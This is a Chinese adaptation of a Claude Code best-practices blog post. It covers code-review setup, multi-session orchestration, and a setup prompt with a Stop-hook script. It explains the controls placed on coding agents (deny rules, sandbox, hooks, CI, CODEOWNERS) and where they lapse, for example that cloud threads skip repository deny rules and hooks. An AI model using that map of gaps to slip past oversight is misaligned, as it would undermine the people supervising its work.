原文的 `REVIEW.md` 模板包含两条容易遗漏的要求。一个 bug 如果属于重复模式，要明确指出，以便修复所有同类位置。某部分发生修改时，要检查那里上次出过的问题。完整中文译例如下。

```markdown
# 评审说明

本仓库的故障意味着[最严重的后果，例如“一个人看到另一个人的数据”]。这始终属于 Important。

- 对行为的判断，必须用文件和行号作为证据。
- 如果 bug 是某种重复模式的一部分，要指出来，让每处都得到修复。
- 修改[这个部分]时，检查[上次在这里出过的问题]。
- 跳过 lockfile、生成代码，以及 CI 已经检查的事项。
- 风格和命名属于 Nit，最多报告五条。
```

Code Review 再次评审 PR 时会关注新变化，自建评审器也应如此，并限制轮数。可以回看最近十个已合并 PR，按前述三档风险分类，把最高风险的路径写进 CODEOWNERS，避免由改动作者自行决定是否跳过人工审查。

PR 可以拆成三项职责。全新上下文的智能体找问题，正在处理 PR 的智能体修问题，而能否合并由 PR 产生之前就确定的规则决定。尽量不要让写代码的智能体评审或批准自己的工作。

在本机运行 `/ship`，Claude 会开 PR、调用 `/code-review`，并处理失败检查、合并冲突或团队评论。这仍发生在当前会话中，电脑要保持唤醒，分支也要保持不变。已有 PR 只想持续跟进时，可用 `/steward`。没有 `/ship` 时先更新 Claude Code。它计入普通 Claude Code 用量，不包含 Approvals，还会提交待处理改动，公开仓库例外，并以你的身份跑测试，所以先看 `git status`，只用于你信任所有可合并者的仓库。

团队级可以由管理员为 GitHub 仓库开启 **Claude Ship**。Code Review 找问题，PR Steward（beta）处理问题，其设计目标是不批准或合并，Claude Approvals（beta）依据仓库策略文件批准。它适用于 Team 和 Enterprise，按 Token 计费，先设费用上限。Approvals 先开 observe mode，再决定是否批准。策略文件也交给 CODEOWNERS 维护，并有规则明确点名 Code Review，否则自动评审可能停止。observe mode 使用的 Claude 评审仍收费。

先在一个仓库安装评审即可。`/install-github-app` 可选 GitHub Action 评审工作流，但 token 会成为仓库密钥，暴露范围与其他 CI 密钥相同。Team 或 Enterprise 的 Owner 也可直接开启 Code Review，它从 usage credits 计费，同样先设上限。合并 `REVIEW.md` 并放进 CODEOWNERS，分支还应要求所有对话解决，因为 Claude 的评审本身不会阻止合并。

较大改动可在开 PR 前加一轮独立复核，小改动不一定值得额外用量。

```text
开 PR 前，把任务和 diff 交给一个子智能体，要求它依据默认分支的 REVIEW.md 报告发现。再让另一个智能体对照代码核实这些发现。
修复站得住脚的项，其余在 PR 中写明理由。一轮就够。
```

每隔几周，可以从漏过的 bug 反过来改进测试与评审规则。原文说这一步要在本机执行，因为云端不支持这里使用的 `gh pr`。

```text
我想避免相同 bug 漏过两次。用 gh 回看最近 50 个已合并 PR 的评审评论和 revert，找出至少在两个 PR 中出现的问题。
对 CI 或 REVIEW.md 尚未覆盖的每项问题，提议一个测试或 lint 规则。如果这些手段抓不到，再给 REVIEW.md 提议一句规则。附 PR 链接，目前只列清单。
```

`Code Review` 与 `/code-review` 会自动读取已合并的 `REVIEW.md`，因此 PR 不能修改自己的评审标准，GitHub Action 不会自动读取。对 Code Review 来说，降低严格度的条款，例如限制 Nit 数量，只有默认分支受保护时才生效。原文还限定，有效 ruleset 要么限制更新，要么要求新提交后失效的批准，或要求最后一次推送之后的批准。Claude 可以以你的身份解决评论对话，所以要读那些未修复便关闭的讨论。

## 六、编排：一个会话启动其他会话

你可以不再亲手启动每一个会话：让**一个主会话当编排器（orchestrator）**——它拆分工作、为每个任务启动一个会话、并跟踪它们的回报。你从一个对八个会话，变成只对一个会话说话。

**Claude Code Projects**（beta，逐步放量）里，主会话是 **coordinator**，为每个任务启动一个 **thread**。默认情况下 thread 在云端的独立机器上运行，就绪时汇报，并持续盯它的 PR。主会话看到的是报告，而不是每一步。如果你还没有 Projects，可以进 waitlist（Team/Enterprise 请 Owner 开启），或每个任务跑一次 `claude --cloud`。

一条编排器提示词可以短成这样：

> 把 web app 从 v1 API 迁走，它下个月就停用了。当代码里不再有任何对 v1 的调用、并且有一个测试证明用户仍然保持登录时，就算完成。移动端路由这次先别动，留到之后的 thread。

Claude 自己拆分、启动 thread、跟踪它们，上下文管理自动处理。

### 6.1 一个 thread 能从你的仓库继承到什么

| 设置 | 你的机器 | 云端会话（单仓库） | 云端 Project thread |
|---|---|---|---|
| 根目录的 CLAUDE.md | 有 | 有 | 有 |
| Auto Mode | 默认有 | 通常有，但检查下拉框 | 默认有 |
| 仓库里的 deny rule 和 hooks | 有 | 有 | 无 |
| 仓库里的 skills | 有 | 有 | 通常有 |
| PR 上的 CI | 有 | 有 | 有 |

云端 thread **不读仓库里的 `.claude/settings.json`**——规则和 hook 该拦的，要靠 CI 和评审去补。thread 会拿到项目说明（project instructions），但那仍然只是提示词，不是强制执行。

### 6.2 从日程或事件启动

**定时任务（scheduled task，research preview）** 可以从日程或事件（新 PR、夜间构建失败）启动会话，用 **`/schedule`** 配置。**Claude Tag**（Team/Enterprise）则从 Slack 线程里启动工作。

几条实用的提醒：thread 从默认分支启动，所以先把 `scripts/check.sh` 和 `verify` skill 合并进去再建 Project；thread 默认跑 Opus，可以给主会话和 thread 分别设模型；「一次最多跑三个 thread」只是一句请求，并没有硬性设置。

### 6.3 Project 的配置、提示词与额外限制

先把检查脚本和验证技能合并到默认分支，再创建 Project 并添加仓库。在 Project 设置选择云端环境，只给所有 thread 都能使用的主机和密钥。这里 Auto-fix 已默认开启，评论能触发部署的仓库应跳过。General 里的项目指令可以按原文这样写。

```text
这个项目负责[范围，以及对应仓库]。

scripts/check.sh 通过，并且执行过 .claude/skills/verify/SKILL.md，才算完成。汇报时附输出。

[这些测试和文件]不能改，因为它们决定验收是否通过。如果其中有错，或访问不到所需内容，停下来报告阻塞原因，不要绕过。

在[离开仓库的操作，例如部署或发消息]之前问我。完成后开 PR。
```

想先看分工、再开始运行，可以这样请求。

```text
需要完成以下事项。
1. [任务和原因]，当[检查条件]满足时完成。
2. [任务和原因]，当[检查条件]满足时完成。它依赖第一项，所以等第一项合并再开始。
先提议 thread，等我同意再启动。最多同时运行三个，不要让两个 thread 修改相同文件。若汇报没有检查输出，就让它回去补。
```

每个 thread 都是完整会话，要计入套餐用量。除了独立设置模型，还要注意三点。云端 thread 能使用账号上的全部连接器，新连接服务时应重新检查。thread 如果请求权限，会等你在该 thread 中回答。也可以让 thread 在本机运行，让本机规则和 hooks 生效。原文前面那条“三个并发”仍然只是请求，产品没有对应的硬性数量开关。

## 结语：把更大的任务交给 Claude

回到开头那张表：**引导交给模型，审批交给 Auto Mode，说不交给 deny rule 和环境，检查交给测试、hook、CI 和一个全新上下文的评审者，启动会话交给你自己或一个主会话。**

你仍然在那儿，但只负责两件事——启动第一个会话，然后审阅回来的东西。给 Claude 更大的任务；把检查和 CI 设好，让任何东西在通过之前都合并不进去；把环境设好，让 Claude 只能触达它真正需要的东西；然后去找会话还在哪里卡住、还需要你——**那就是下一件要交出去的事。**

## 附录：一个可以一键配置的 master setup prompt

Lydia 在文末给了一个可直接粘贴的 prompt，下面保留其完整中文译写。原文脚本的阈值使用 `-gt 3`，即第 4 次失败时才放行，原文注释称“three tries”。这里保留原代码，并说明这个差异，以免把它误认为严格的三次调用上限。

使用方式如下，在本机的仓库根目录下贴进 Claude Code，它会先检查你已经有什么、再帮你补上缺的，过程中还会问你一些问题，所以跑的时候人最好守在旁边。下面是它的完整内容：

```text
# 为长时间运行的会话配置这个仓库

我想在云端会话里交给你一个大任务，让它一直跑，并且信任最后回来的 PR。当我同意修的缺口都提交到一个新分支上、你给我演示过检查确实在工作、并且我拿到一份还需要我自己做的事情清单时，就算完成。

### 好的配置是什么样的
把下面这些对应到我的技术栈上。Claude Code 变化很快，所以每一项设置都要对照我的版本和 Claude Code 文档核实。如果文档和这份清单不一致，以文档为准，并告诉我。

1. **指令。** CLAUDE.md 里只放你从代码里看不出来的东西，再加上跑测试的命令。不要目录导览，不要全大写，每条规则都说明原因。不能破的规则改成 deny 规则、hook 或 CI 检查。
2. **Auto mode。** 旧的 allow 规则会绕过分类器，所以我不需要的那些应该删掉。我信任的仓库和主机放进 ~/.claude/settings.json 的 `autoMode.environment`，保留 "$defaults"。它不会从仓库里读取，也不会带到云端。
3. **Deny 规则**，写在 .claude/settings.json 里，针对无法撤销的操作：每个含密钥的被忽略文件一条 Read 规则，会丢掉未提交工作、合并、发布、部署或删除数据的命令写 Bash 规则。home 目录里的 key 在我自己的配置里加 Read 规则。Bash 规则只匹配命令的文本。
4. **沙箱**，写在我自己的配置里：`sandbox.enabled` 和 `failIfUnavailable` 设为 true，`allowUnsandboxedCommands` 和 `autoAllowBashIfSandboxed` 设为 false，我 shell 里的每个 token 都在 `sandbox.credentials.envVars` 里加一条 deny。测试要先有自己的一份填假值的 env 文件。测试 runner 绝不放进 `excludedCommands`。原生 Windows 跳过这一项。
5. **云端环境。** Limited 网络访问，只放行我们需要的域名；setup script 在五分钟以内；测试值放在环境变量里；真实的 key 只以权限范围最小的 network secret 形式存在。
6. **检查。** 为第一个任务写验收测试，在改任何代码之前由我审；在 .claude/skills/verify/SKILL.md 写一个真正把项目跑起来的 skill；再写一个 scripts/check.sh，能在 Ubuntu 上从全新的 clone 运行，自己启动所需的服务，保持快速，只要有失败就以错误码退出。
7. **Stop hook。** 在 .claude/settings.json 里给 Stop 加一个 command hook，使用 `"command": "bash"` 和 `"args": ["${CLAUDE_PROJECT_DIR}/.claude/hooks/on-stop.sh"]`，脚本用本 prompt 末尾那份，原样复制。Edit deny 规则保护 hook 文件夹、各个 settings 文件、check.sh 和验收测试。
8. **CI。** 在每个 PR 上运行 check.sh，再加上 hook 里嫌太慢的那些检查。CODEOWNERS 列出所有决定什么能通过的文件，以及高风险路径。默认分支要求走 PR、按名字要求 CI job、code owner 审查（除非只有我一个人）、对话全部解决、分支保持最新，并且对管理员同样生效。部署用的 key 放在只有默认分支能用的 GitHub environment 里。
9. **审查。** PR 上有一个 Claude 审查者，还有一份简短的 REVIEW.md，写明在这里什么叫故障、要求以文件和行号作为证据、跳过 CI 已经检查的东西、nit 最多五条。在 Team 或 Enterprise 上，审查者可以是 Claude Ship，Approvals 先用观察模式，它的策略文件放进 CODEOWNERS，并有一条规则点名 Code Review。
10. **Projects。** 云端 thread 不会加载仓库里的 deny 规则和 hook，所以项目指令里要写明什么叫完成、什么不能碰，剩下的由 CI 兜住。

### 怎么做

**先看。** 检查我的 Claude Code 版本、CLAUDE.md 文件、rules、skills、hooks、.claude/settings.json、测试和 CI 怎么跑、CODEOWNERS，以及默认分支上的规则（用 gh，只读）。有些文件里可能有密钥，我不想让它们出现在这份对话记录里。所以不要打开 ~/.claude.json 和我的 .env 文件，~/.claude/settings.json 和 .claude/settings.local.json 用 jq 列出键名、数一下规则条数。给我一张简短的表，对十项中的每一项写明我已经有什么、缺什么、什么不适用，并告诉我风险最高的三个缺口是哪些、为什么。

**找不到的就问，** 一次问一个，并附上你的最佳猜测：我用的是什么套餐、这里有哪些操作无法撤销、哪些路径是高风险的、谁来审查、一次合并或一条评论会不会触发部署，以及我想先交出去的是哪个任务、它怎样算完成。然后提议哪些要修、哪些跳过。一套我看得懂的小配置，好过一套完整的配置。

**在新分支上修，** 先修风险最高的，开始之前先确认我没有未提交的改动。每一处改动，用两句话告诉我它在防什么，给我看 diff，等我同意后再提交。deny 规则放到最后、一次性加，因为它们会立即生效，会挡住你自己的编辑。push、GitHub 设置和我自己的配置文件留给我，给我代码片段或步骤就行。如果有什么被拦下了，告诉我该怎么做，不要绕过去。

**演示它能用，** 在临时文件夹里的一份全新 clone 里做，这样我被忽略的文件都不会在里面。把 CLAUDE_CODE_REMOTE 设为 true、CLAUDE_PROJECT_DIR 设为那份 clone，自己跑一下 on-stop.sh：一次原样跑，一次带上一个你故意弄坏的测试。给我看输出和退出码，应该先是 0、再是 2，跑完后删掉 /tmp/check.tries。只用假的密钥，不做任何真正的发布、push 或部署。如果我用的不是 Ubuntu，就给我一个在云端会话里测试这件事的 prompt。

**最后告诉我接下来要做什么：** 需要我自己跑的命令（比如 /doctor prompt-audit、/permissions、/auto-mode-setup 和 /install-github-app），GitHub 和 claude.ai 上要设置什么，我的云端环境要填的值，第一个任务用的 prompt.txt，以及（如果我有 Projects）项目指令。还要告诉我你哪些没能检查。

### hook 脚本

~~~bash
#!/bin/bash
# .claude/hooks/on-stop.sh

# 只在云端会话里执行
[ "$CLAUDE_CODE_REMOTE" = "true" ] || exit 0
cd "$CLAUDE_PROJECT_DIR" || exit 2

# 检查通过，Claude 可以停下
if bash scripts/check.sh > /tmp/check.log 2>&1 < /dev/null; then
  rm -f /tmp/check.tries; exit 0
fi

# 试了三次还是失败，就让 Claude 停下
echo try >> /tmp/check.tries
if [ "$(wc -l < /tmp/check.tries)" -gt 3 ]; then
  rm -f /tmp/check.tries
  echo '{"systemMessage": "scripts/check.sh is still failing after three tries"}'
  exit 0
fi

# 把失败的内容给 Claude 看，把它打回去
echo "scripts/check.sh failed:" >&2
tail -n 80 /tmp/check.log | tail -c 8000 >&2
echo "If a check is wrong or you can't reach something, don't work around it. Say what's blocking you." >&2
echo "Checks failed"
exit 2
~~~
```

## 参考资料与延伸阅读

这篇文章可以直接交给 Claude，但作者也希望使用者自己读一遍，因为每项设置是否适用取决于项目和目标。

本文整理自 Anthropic Claude Code 团队 Lydia Hallie 的官方博客文章。原文是事实核对依据，本文调整中文章节顺序并增加解释，未把中文表达等同于原文逐字措辞。

**[1] Rethinking Claude Code best practices** — Lydia Hallie（Anthropic, Claude Code 团队）
https://claude.dev/blog/rethinking-claude-code-best-practices/

原文四部分结构为 Steering / Approving / Checking / Orchestrating，并附一份可直接粘贴进会话的「master setup prompt」，把文中十条建议翻译成你技术栈的一键配置。文中关键数字：Auto Mode 研究 1,053 名测试者、人类捕获率约 14%、Auto Mode 拦截率 89%；Auto Mode 连续拦 3 次或累计 20 次后升级为人审批；hook 退出码 0/2/1 语义；hook 10 分钟后取消；停止检查设重试阈值，附录代码在第 4 次失败时放行；`REVIEW.md` nit 上限 5 条；一个 PR 曾跑 50+ 轮评审。

**延伸阅读（中文转述，供术语对照）**

- 微信公众号《Rethinking Claude Code best practices》中文版：https://mp.weixin.qq.com/s/pJSAP1JX0RdaWzID8C8GbQ
- 知乎《重新思考 Claude Code 最佳实践：Anthropic 内部的长周期与并行 Agent 工作流》：https://zhuanlan.zhihu.com/p/2108865137318941253

**原文使用的官方资料**

- 指令与权限包括[提示词审计](https://code.claude.com/docs/en/memory#audit-your-instruction-files)、[Auto Mode 默认设置及研究](https://claude.com/resources/articles/auto-mode-default-in-claude-code)、[分类器技术介绍](https://www.anthropic.com/engineering/claude-code-auto-mode)、[信任配置](https://code.claude.com/docs/en/auto-mode-config)、[权限规则语法及限制](https://code.claude.com/docs/en/permissions)、[回退功能的限制](https://code.claude.com/docs/en/checkpointing#limitations)。
- 环境隔离包括[沙箱](https://code.claude.com/docs/en/sandboxing)、[沙箱设置与测试](https://code.claude.com/docs/en/sandbox-setup)、[沙箱故障排查](https://code.claude.com/docs/en/sandbox-troubleshooting)、[隔离环境选型](https://code.claude.com/docs/en/sandbox-environments)、[云端会话](https://code.claude.com/docs/en/claude-code-on-the-web)、[云端环境和网络密钥](https://code.claude.com/docs/en/cloud-environments)、[自托管环境](https://code.claude.com/docs/en/self-hosted-environments)。
- 验证与评审包括[团队如何看待验证](https://claude.dev/blog/how-the-claude-code-team-thinks-about-verification/)、[运行和验证应用](https://code.claude.com/docs/en/skills#run-and-verify-your-app)、[目标条件](https://code.claude.com/docs/en/goal)、[Hooks](https://code.claude.com/docs/en/hooks)、[Hooks 指南](https://code.claude.com/docs/en/hooks-guide)、[Anthropic 的代码评审实践](https://claude.dev/blog/solving-code-review-at-anthropic/)、[评审方式比较](https://code.claude.com/docs/en/code-review#compare-ways-to-get-a-review)、[自定义评审标准](https://code.claude.com/docs/en/code-review-customize)、[Claude Ship](https://code.claude.com/docs/en/claude-ship)。
- GitHub 的配置依据包括[CODEOWNERS](https://docs.github.com/en/repositories/managing-your-repositorys-settings-and-features/customizing-your-repository/about-code-owners)、[Rulesets](https://docs.github.com/en/repositories/configuring-branches-and-merges-in-your-repository/managing-rulesets/about-rulesets)、[部署环境](https://docs.github.com/en/actions/how-tos/deploy/configure-and-manage-deployments/manage-environments)。
- 会话编排包括[Projects](https://code.claude.com/docs/en/claude-projects)、[Projects 候补名单](https://claude.com/form/projects)、[云端计划任务](https://code.claude.com/docs/en/routines)、[Claude Tag](https://claude.com/product/tag)。还可阅读[官方最佳实践文档](https://code.claude.com/docs/en/best-practices)和[作者演讲](https://youtu.be/vlfCjWuv4es)。
